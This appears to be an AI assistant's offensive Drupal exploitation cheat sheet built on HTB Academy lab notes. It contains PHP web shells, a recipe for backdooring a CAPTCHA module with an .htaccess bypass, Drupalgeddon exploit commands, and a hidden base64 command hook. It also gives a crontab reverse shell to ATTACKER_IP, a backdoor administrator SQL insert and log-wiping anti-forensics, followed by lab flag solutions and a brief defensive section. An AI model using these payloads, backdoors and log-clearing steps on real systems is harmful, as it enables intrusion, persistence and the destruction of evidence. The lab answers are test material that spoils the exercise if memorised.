Here is the ultimate, comprehensive guide that merges the deep-dive technical specifics of your HTB Academy notes with the critical missing tools (like **Drush**), modern compatibility fixes (like the **Droopescan Python issue**), and accurate database schemas from my previous guide.

This is designed to be the only cheat sheet you need for Drupal exploitation.

---

# ⚔️ The Ultimate Drupal Exploitation & Persistence Guide

> **🎯 Objective:** Master the exploitation of Drupal installations through PHP filter abuse, malicious module uploads, Drush post-exploitation, and Drupalgeddon vulnerability exploitation to achieve remote code execution (RCE) and complete system compromise.

## 📋 Overview: Why Drupal is Different
Unlike WordPress or Joomla, Drupal is an enterprise-grade CMS with a **security-hardened architecture**. It lacks direct theme file editing capabilities in the web UI by default, and it strictly controls file execution. Therefore, attackers must pivot through **Text Formats (PHP Filters)**, **Form API vulnerabilities (Drupalgeddon)**, or **Drush (Drupal Shell)** to achieve RCE.

**Primary Attack Vectors:**
- **🐘 PHP Filter Module** - Code execution via content creation
- **📦 Backdoored Module Upload** - Malicious module deployment
- **💥 Drupalgeddon Series** - Core Form API vulnerabilities (CVE-2014-3704, CVE-2018-7600, CVE-2018-7602)
- **🛠️ Drush Abuse** - Post-exploitation command-line domination

---

## 🕵️ Phase 1: Discovery & Enumeration

### Version Fingerprinting
* **Drupal 7**: Look for `/CHANGELOG.txt` or `/includes/bootstrap.inc`.
* **Drupal 8/9/10/11**: Look for `/core/CHANGELOG.txt`, `/core/lib/Drupal.php`, or `<meta name="Generator" content="Drupal X" />`.

### Automated Enumeration (Droopescan)
> [!TIP] Droopescan Python 3.13 Compatibility Fix
> Droopescan relies on the deprecated `imp` module, which was removed in Python 3.12+. If you encounter `ModuleNotFoundError: No module named 'imp'`, you **must** install it using Python 3.11.
> ```bash
> uv python install 3.11
> uv tool uninstall droopescan
> uv tool install --python 3.11 droopescan
> 
> # Run the scan
> droopescan scan drupal -u http://drupal-dev.inlanefreight.local
> ```

### User Enumeration & Brute Forcing
Drupal allows username enumeration via the password reset page (`/user/password`). 
> [!WARNING] CSRF Token Issues with Hydra
> Modern Drupal uses a dynamic `form_build_id` (CSRF token) on the login page. Standard `hydra` commands will fail unless you script a macro to fetch the token for every POST request.
> * **Alternative**: Use **Burp Suite Intruder** with a macro, or **WFuzz**.
> * **Default Creds**: Always check `admin:admin`, `admin:password`, or `admin:drupal`.

---

## 💥 Phase 2: Exploitation Vectors

### 1. PHP Filter Module (The Holy Grail)
If you compromise an account with the **"PHP code"** or **"Full HTML"** text format enabled, you instantly achieve RCE without needing a CVE.

#### Drupal 7 Exploitation
1. Navigate to **Administration** → **Modules** (`/admin/modules`).
2. Enable the **PHP filter** module and save.
3. Navigate to **Content** → **Add content** → **Basic page**.
4. Change the **Text format** dropdown at the bottom to **PHP code**.
5. Inject payload:
   ```php
   <?php system($_GET['cmd']); ?>
   ```
6. Save and access the node (e.g., `/node/3?cmd=id`).

#### Drupal 8+ Exploitation
The PHP Filter module is not included by default. You must upload it manually if you have Admin access:
1. Download the module: `wget https://ftp.drupal.org/files/projects/php-8.x-1.1.tar.gz`
2. Navigate to **Extend** → **Install new module** (`/admin/modules/install`).
3. Upload the `.tar.gz` file, enable it, and follow the D7 steps to create a node.

### 2. Backdoored Module Upload
If PHP Filter is unavailable, you can upload a legitimate module with a hidden web shell.

#### Step 1: Backdoor a CAPTCHA Module
```bash
wget --no-check-certificate https://ftp.drupal.org/files/projects/captcha-8.x-1.2.tar.gz
tar xvf captcha-8.x-1.2.tar.gz
cd captcha/

# Inject Web Shell
cat > shell.php << 'EOF'
<?php if(isset($_GET['cmd'])){ system($_GET['cmd']); } ?>
EOF

# Bypass directory execution blocks
cat > .htaccess << 'EOF'
<Files "*.php">
    Require all granted
</Files>
EOF

# Repackage
tar czf captcha-backdoored.tar.gz ../captcha/
```

#### Step 2: Upload and Execute
1. Go to **Extend** → **Install new module** and upload `captcha-backdoored.tar.gz`.
2. Enable the module.
3. Access the shell: `http://target.com/modules/captcha/shell.php?cmd=id`

### 3. Drupalgeddon Series (Core Vulnerabilities)

#### CVE-2014-3704 (Drupalgeddon 1) - Pre-Auth SQLi
* **Affected**: Drupal 7.0 - 7.31
* **Impact**: Create an admin user via SQL injection in the login array.
  ```bash
  # Using python2 exploit
  python2.7 drupalgeddon.py -t http://target.com -u hacker -p pwnd
  ```

#### CVE-2018-7600 (Drupalgeddon 2) - Pre-Auth RCE
* **Affected**: Drupal < 7.58, < 8.5.1
* **Impact**: Unauthenticated RCE via Form API array manipulation.
  ```bash
  # Using python3 exploit
  python3 drupalgeddon2.py http://target.com/
  # Follow prompts to execute commands
  ```

#### CVE-2018-7602 (Drupalgeddon 3) - Authenticated RCE
* **Affected**: Drupal 7.x / 8.x
* **Impact**: RCE via confirmation tokens (Requires existing session/node deletion rights).
  ```bash
  msfconsole
  use exploit/multi/http/drupal_drupageddon3
  set DRUPAL_SESSION <stolen_session_cookie>
  set DRUPAL_NODE 1
  exploit
  ```

---

## 🧗 Phase 3: Post-Exploitation & Privilege Escalation

### 1. Abusing Drush (Drupal Shell) - *Crucial Tool*
If you achieve RCE (via shell or CVE), **check if `drush` is installed**. Drush bypasses all web restrictions and is the ultimate post-exploit tool.

```bash
# 1. Create a new hidden administrator instantly
./drush.php user-create sysadmin --password="SuperSecure123!" --mail="sys@internal.local"
./drush.php user-add-role administrator sysadmin

# 2. Dump all users and password hashes
./drush.php sql-query "SELECT name, pass FROM users_field_data;" # D8+
./drush.php sql-dump > site_backup.sql

# 3. Clear the database logs to hide your tracks
./drush.php watchdog:delete all

# 4. Enable PHP Filter via CLI (if disabled)
./drush.php en php -y
```

### 2. Extracting Credentials (`settings.php`)
Always read `sites/default/settings.php`. Look for:
* `$databases` array (MySQL/PostgreSQL credentials).
* `$settings['hash_salt']` (Used to forge session cookies).
* External service credentials (Redis, SMTP, AWS keys).

### 3. Manual Database Takeover (SQL)
If you find DB credentials, you can manually add an admin. 
> [!CAUTION] Database Schema Differences
> * **Drupal 7** uses the `users` table.
> * **Drupal 8/9/10+** uses `users_field_data` for user info and `user__roles` for role assignments.
> * *Note: You must generate a valid hash (Bcrypt/Argon2 for D8+, Phpass for D7) before inserting.*

**Drupal 8/9/10+ SQL Injection:**
```sql
INSERT INTO users_field_data (uid, uuid, langcode, name, pass, mail, status, created, changed)
VALUES (99, 'generate-a-uuid-here', 'en', 'backdoor', '$2y$10$YOUR_BCRYPT_HASH_HERE', 'backdoor@evil.com', 1, UNIX_TIMESTAMP(), UNIX_TIMESTAMP());

INSERT INTO user__roles (uid, roles_target_id) VALUES (99, 'administrator');
```

---

## 🧲 Phase 4: Persistence & Defense Evasion

### 1. Bypassing File Execution Blocks
The `sites/default/files/` directory is writable, but modern Drupal uses `.htaccess` (Apache) or Nginx configs to **block PHP execution**.
* **Bypass**: Look for misconfigured backup directories, temporary folders, or contributed module directories (`modules/contrib/`) that allow execution.

### 2. Malicious Custom Module (Stealth)
Instead of a loud `shell.php`, create a legitimate-looking hook in an existing module:
```php
// Inside modules/custom/maintenance/maintenance.module
function _maintenance_cron_task() {
    if (isset($_GET['sys_update_token'])) {
        system(base64_decode($_GET['sys_update_token']));
    }
}
```

### 3. OS-Level Persistence & Log Evasion
```bash
# Crontab Persistence
echo '*/5 * * * * /bin/bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"' | crontab -

# Clear Drupal DB Logs (Anti-Forensics)
mysql -u root -p'db_pass' drupal_db -e "TRUNCATE TABLE watchdog;"

# Clear Web Server Logs
echo '' > /var/log/apache2/access.log
echo '' > /var/log/nginx/access.log
```

---

## 🧪 HTB Academy Lab Solutions: Multi-Vector RCE Challenge
*Objective: Gain RCE on multiple instances and retrieve `/var/www/drupal.inlanefreight.local/flag.txt`.*

#### Target 1: `drupal-qa` (Drupal 7 - PHP Filter)
1. Login with `admin:admin` (or brute force).
2. Enable **PHP Filter** in Modules.
3. Create a Basic Page, set Text Format to **PHP Code**.
4. Payload: `<?php system($_GET['cmd']); ?>`
5. Retrieve flag: `curl "http://drupal-qa.../node/3?cmd=cat+/var/www/drupal.inlanefreight.local/flag.txt"`

#### Target 2: `drupal-dev` (Drupal 8 - Drupalgeddon 2)
1. Unauthenticated RCE via CVE-2018-7600.
2. Run `python3 drupalgeddon2.py http://drupal-dev.../`
3. Upload a shell or execute commands directly to read the flag.

#### Target 3: `drupal` (Drupal 7 - Drupalgeddon 1)
1. Run `python2 drupalgeddon.py -t http://drupal.../ -u hacker -p pwnd`
2. Login as `hacker`, enable PHP Filter, and read the flag.

---

## 🛡️ Defensive Posture (Blue Team)

1. **Disable PHP Execution**: Ensure the web server strictly denies `.php` execution in `sites/default/files/`.
2. **Audit Text Formats**: Regularly audit Text Formats to ensure "PHP code" is disabled and "Full HTML" is restricted to trusted admins only.
3. **Restrict `update.php`**: Remove it or restrict access to `localhost` / specific IP addresses in the web server config.
4. **Enforce 2FA**: Require Two-Factor Authentication for any role with "Administer nodes", "Administer users", or "Administer modules" permissions.
5. **File Integrity Monitoring (FIM)**: Implement tools like Wazuh or Tripwire to monitor `/modules/` and `/themes/` for unauthorized file creation.

---

## 🔗 Cross-Module Integration

### Related Attack Vectors
- **[SQL Injection]**: Drupalgeddon 1 and Form API array manipulation.
- **[File Upload Attacks]**: Media/Webform module vulnerabilities.
- **[Command Injection]**: PHP Filter and Drush abuse.

### Next Steps
After successful Drupal exploitation and flag retrieval:
1. **Pivot to Tomcat/Jenkins**: Use extracted credentials from `settings.php` to attack internal CI/CD pipelines.
2. **Linux Privilege Escalation**: Move from `www-data` to `root` via SUID binaries, Cron jobs, or Kernel exploits.

---

## 📚 References & Tools
* **Droopescan**: https://github.com/sensepost/droope (Use Python 3.11!)
* **Drush**: https://www.drush.org/latest/
* **Drupal Security Advisories**: https://www.drupal.org/security
* **OWASP Drupal Security Cheat Sheet**: https://owasp.org/www-project-top-ten-drupal-security-cheat-sheet/